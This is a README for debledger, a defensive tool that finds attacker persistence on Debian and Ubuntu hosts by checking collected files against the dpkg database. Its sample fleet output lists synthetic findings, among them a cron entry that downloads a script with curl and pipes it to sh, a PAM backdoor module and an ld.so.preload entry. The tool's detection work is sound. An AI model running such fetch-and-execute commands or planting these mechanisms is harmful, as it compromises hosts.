# debledger

[![CI](https://github.com/SlateGitOrg/debledger/actions/workflows/ci.yml/badge.svg)](https://github.com/SlateGitOrg/debledger/actions/workflows/ci.yml)

![debledger](assets/hero.png)

debledger is a Linux persistence triage tool for Debian and Ubuntu hosts. It reads a triage collection (a directory tree or a `.tar.gz` plus a manifest), checks every collected file against the dpkg database, parses cron, systemd, PAM, sudoers, SSH keys and other startup hooks, and reports what an attacker may have left behind, per host and across a fleet. It uses only the Python standard library plus PyYAML. The data in this repository is synthetic.

## The problem

After a web shell on a set of Ubuntu web servers, responders look for a modified `sshd`, a PAM backdoor module, a systemd unit or cron job, an extra SSH key. Hash lookups against threat intelligence miss custom builds, and reviewing `/etc` by hand across a dozen servers is slow. The package database already records what every package-owned file should hash to, but a naive comparison drowns in legitimately edited config files and dpkg diversions. debledger uses the ledger as the reference and models those sources of noise explicitly.

## How it works

```mermaid
flowchart LR
    A[Triage collection<br/>directory or tar.gz + manifest] --> B[Snapshot reader<br/>rehash, integrity check]
    A --> C[dpkg database<br/>status, md5sums, list, diversions]
    B --> D[Ledger classifier<br/>owned, conffile, diverted, unowned]
    C --> D
    B --> E[Config parsers<br/>cron, systemd, PAM, sudoers,<br/>SSH keys, ld.so.preload, rc, apt]
    D --> F[Persistence rules]
    E --> F
    G[YAML allowlist] --> F
    F --> H[Per-host findings]
    H --> I[Fleet matrix]
```

- `debledger.dpkg` parses `status` (stanzas, continuation lines, `Conffiles:` with md5), `info/*.md5sums`, `info/*.list` and `diversions`.
- `debledger.snapshot` reads the collection and recomputes md5 and sha256 for each file. A mismatch with the manifest is a collection-integrity error, reported separately from findings.
- `debledger.ledger` assigns each file one class: `owned-ok`, `owned-modified` (high for binaries and libraries), `conffile-modified` (expected; a unified diff is shown when the packaged original was collected), `diverted` (compared with the hash of the file the package shipped), `owned-missing`, or `unowned` (in a persistence location, or executable under a system path).
- `debledger.parsers` reads configs rather than grepping them, so a finding names the exact unit, line or key.
- `debledger.rules` combines ledger classes and parsed content, for example a PAM line that references an unowned `.so`, an `ExecStart` under `/dev/shm`, or a cron command that downloads and pipes to a shell.
- `debledger.fleet` builds the findings matrix and groups the same finding across hosts.
- `debledger.synth` generates the dpkg database and the host collections with ground truth.

## Quick start

```bash
python3 -m venv .venv
.venv/bin/pip install -e ".[dev]"

# generate 12 synthetic hosts, scan them, and explain one path
.venv/bin/debledger demo --out .tmp/demo-hosts

# or run the steps yourself
.venv/bin/debledger fleet .tmp/demo-hosts
.venv/bin/debledger scan .tmp/demo-hosts/web05 --format json
.venv/bin/debledger explain web05 /etc/pam.d/sshd --root .tmp/demo-hosts
```

`scan`, `fleet` and `demo` accept `--format {markdown,json}`, `--allowlist FILE`, `--no-allowlist`, `--min-severity` and `--fail-on`; `explain` accepts `--format`, `--allowlist` and `--no-allowlist` and always exits 0 on success (exit code 1 when a finding at or above that severity exists or a collection is damaged). An unreadable collection, a malformed allowlist or a manifest entry without a `path` exits 2 with a one-line message.

The allowlist is loaded from `--allowlist FILE`, otherwise from `allowlist.yaml` in the directory that holds the collections (the fleet directory, or the directory of a tarball). `scan hosts/web01`, `explain web01 PATH --root hosts` and `fleet hosts` therefore all read `hosts/allowlist.yaml`; `--no-allowlist` turns it off.

## Example output

From `debledger demo` (seed 139). The fleet matrix lists each finding once, with an `X` under each host that has it; the host columns are `web01` to `web12`.

```text
$ debledger fleet hosts

Hosts: web01, web02, web03, web04, web05, web06, web07, web08, web09, web10, web11, web12

| Severity | Rule | Path | Subject | 01 | 02 | 03 | 04 | 05 | 06 | 07 | 08 | 09 | 10 | 11 | 12 |
|---|---|---|---|:-:|:-:|:-:|:-:|:-:|:-:|:-:|:-:|:-:|:-:|:-:|:-:|
| high | CMD-EXEC-TMPFS | `/etc/systemd/system/dbus-helper.service` | `/dev/shm/.x` | . | . | . | . | X | . | . | . | . | . | . | . |
| high | CMD-FETCH-EXEC | `/var/spool/cron/crontabs/www-data` | `curl -fsS http://203.0.113.7/u.sh \| sh` | . | . | . | . | . | . | X | . | . | . | . | . |
| high | LDPRELOAD-ENTRY | `/etc/ld.so.preload` | `/usr/lib/x86_64-linux-gnu/libcext.so` | . | . | . | . | . | . | . | . | X | . | . | . |
| high | LEDGER-MODIFIED-BIN | `/usr/sbin/sshd` | `openssh-server` | . | . | X | . | . | . | . | . | . | . | . | . |
| high | LEDGER-UNOWNED-EXEC | `/usr/lib/x86_64-linux-gnu/libcext.so` |  | . | . | . | . | . | . | . | . | X | . | . | . |
| high | LEDGER-UNOWNED-EXEC | `/usr/lib/x86_64-linux-gnu/security/pam_unix2.so` |  | . | . | X | . | X | . | . | . | . | . | . | . |
| high | PAM-UNOWNED-MODULE | `/etc/pam.d/sshd` | `/usr/lib/x86_64-linux-gnu/security/pam_unix2.so` | . | . | X | . | X | . | . | . | . | . | . | . |
| high | SSH-UNKNOWN-KEY | `/root/.ssh/authorized_keys` | `SHA256:4XDz4HHihjQfQPhoCHSABckjUTfh2f4h1xZf6E5pU3U` | . | . | . | . | . | . | X | . | . | . | . | . |
| high | SUDOERS-NOPASSWD | `/etc/sudoers.d/90-svc` | `svc:ALL` | . | . | . | . | . | . | . | . | X | . | . | . |
| medium | PERSIST-UNOWNED-FILE | `/etc/ld.so.preload` |  | . | . | . | . | . | . | . | . | X | . | . | . |
| medium | PERSIST-UNOWNED-FILE | `/etc/sudoers.d/90-svc` |  | . | . | . | . | . | . | . | . | X | . | . | . |
| medium | PERSIST-UNOWNED-UNIT | `/etc/systemd/system/dbus-helper.service` | `dbus-helper.service` | . | . | . | . | X | . | . | . | . | . | . | . |

$ debledger explain web05 /etc/pam.d/sshd

# web05: /etc/pam.d/sshd

File: 660 bytes, mode 0644, uid 0, gid 0, md5 1936093af32dc34fe42cb090b3534751

## Ledger

- class: conffile-modified (severity info)
- package: openssh-server
- expected md5: 1f64ba578acca57a8255f03cb367f14f
- actual md5: 1936093af32dc34fe42cb090b3534751
- conffile differs from the packaged version (edits are expected)
- packaged original not in the collection, no diff available

## Parsed as pam

- line 4: auth sufficient pam_unix2.so -> /usr/lib/x86_64-linux-gnu/security/pam_unix2.so (ledger: unowned)
- line 8: account required pam_nologin.so -> /usr/lib/x86_64-linux-gnu/security/pam_nologin.so (ledger: owned-ok)
- line 13: session required pam_loginuid.so -> /usr/lib/x86_64-linux-gnu/security/pam_loginuid.so (ledger: owned-ok)
- line 14: session optional pam_keyinit.so force revoke -> /usr/lib/x86_64-linux-gnu/security/pam_keyinit.so (ledger: owned-ok)
- line 16: session optional pam_motd.so motd=/run/motd.dynamic -> /usr/lib/x86_64-linux-gnu/security/pam_motd.so (ledger: owned-ok)
- line 17: session optional pam_motd.so noupdate -> /usr/lib/x86_64-linux-gnu/security/pam_motd.so (ledger: owned-ok)
- line 18: session optional pam_mail.so standard noenv -> /usr/lib/x86_64-linux-gnu/security/pam_mail.so (ledger: owned-ok)
- line 19: session required pam_limits.so -> /usr/lib/x86_64-linux-gnu/security/pam_limits.so (ledger: owned-ok)
- line 20: session required pam_env.so -> /usr/lib/x86_64-linux-gnu/security/pam_env.so (ledger: owned-ok)

## Findings

- high PAM-UNOWNED-MODULE: line 4: auth sufficient pam_unix2.so resolves to /usr/lib/x86_64-linux-gnu/security/pam_unix2.so, which no installed package owns
- info LEDGER-CONFFILE-EDITED: conffile differs from the packaged version (edits are expected)
```

## Design decisions

- **The ledger is the reference, not a feed.** A modified `sshd` is found because its md5 differs from the `md5sums` of `openssh-server`. The trade-off is that this only works for package-owned files and only as well as the collected dpkg database is trustworthy; a tampered database is outside the threat model.
- **Conffiles are compared with the status-file md5 and reported as expected.** An edited `sshd_config` is `conffile-modified` at severity info. The cost is that a malicious edit to a conffile is not flagged by hash alone; the PAM, sudoers and SSH parsers still judge its content.
- **Diversions are resolved before hashing.** A diverted `/usr/bin/vi` is compared with the hash of the file the package really shipped, which removes a false positive that plain `md5sum -c` produces.
- **Parse, do not grep.** Parsers return structured records (cron schedule and user, unit `ExecStart` lines, PAM module paths, key options and fingerprints), so findings name a line or a key. The price is more code and a set of supported formats; unsupported syntax is skipped rather than guessed.
- **The allowlist waives by identity, not by path.** Known units, keys (SHA256 fingerprint) and jobs are listed in YAML. Content rules still run on allowlisted items, so a listed unit that executes from `/dev/shm` is still reported.
- **Output is deterministic.** Findings sort by (host, severity, path) with a unique tie-break, and JSON is byte-identical across runs and across regenerated fleets.

- **`/bin`, `/sbin` and `/lib*` are treated as `/usr/...`.** dpkg lists record either spelling while a merged-/usr host exposes one, so both sides of every lookup are mapped to the `/usr` form (`dpkg.merged_path`). The cost: a file listed under `/bin` that is reported missing is shown under its `/usr/bin` name, and a host that really keeps `/bin/x` and `/usr/bin/x` as different files is not told apart.
- **Known limits of the ledger and rules.** A package-owned file whose package records no md5 is reported `owned-ok` with the detail "no checksum recorded", which means it was not verified. `owned-missing` is `low` for every listed file absent from the collection, so a partial collection produces many of them. The allowlist has no entry for `SUDOERS-NOPASSWD`: a legitimate `NOPASSWD` drop-in is always reported. Archive members up to 4 MiB are cached in memory, 64 MiB in total; larger ones are re-read on demand.
- **Dependencies are not locked.** `pyproject.toml` gives minimum versions and no lockfile is committed.
- **Known limits.** Symlinks are not collected (the collector keeps regular files only), so `*.wants/` links, masked units (`-> /dev/null`) and a symlinked `authorized_keys` are invisible; a persistence mechanism that is only a link is not seen. Systemd drop-ins (`<unit>.d/*.conf` under the unit directories) are parsed for `ExecStart*` and classified as persistence files, but other drop-in locations (`/etc/systemd/system/*.wants`, user units under `~/.config/systemd`) are not. PAM modules are searched in the standard security directories of x86_64, aarch64, armhf, i386, ppc64le, riscv64 and s390x; a module given by absolute path is looked up as written.

## Testing

```bash
.venv/bin/python -m pytest -q
```

161 tests pass. They cover the dpkg parsers on the committed three-stanza `status` fixture, the snapshot reader and integrity errors, every ledger class with a negative case, each parser, every planted item on exactly its planted hosts, allowlist removal, unit overrides, fleet grouping, and byte-identical JSON. Lint and format: `ruff check .` and `ruff format --check .`.

## Project layout

```text
src/debledger/
  dpkg.py        status, md5sums, list and diversions parsers
  snapshot.py    collection reader and manifest verification
  ledger.py      per-file classification against the ledger
  parsers.py     cron, systemd, PAM, sudoers, SSH keys, preload, rc, apt
  commands.py    static checks on command lines
  rules.py       findings and the allowlist
  fleet.py       findings matrix across hosts
  explain.py     per-path explanation
  report.py      Markdown and JSON output
  synth.py       synthetic dpkg database and host collections
  cli.py         command line
tests/           pytest suite and the status fixture
```

## License

MIT, see [LICENSE](LICENSE).
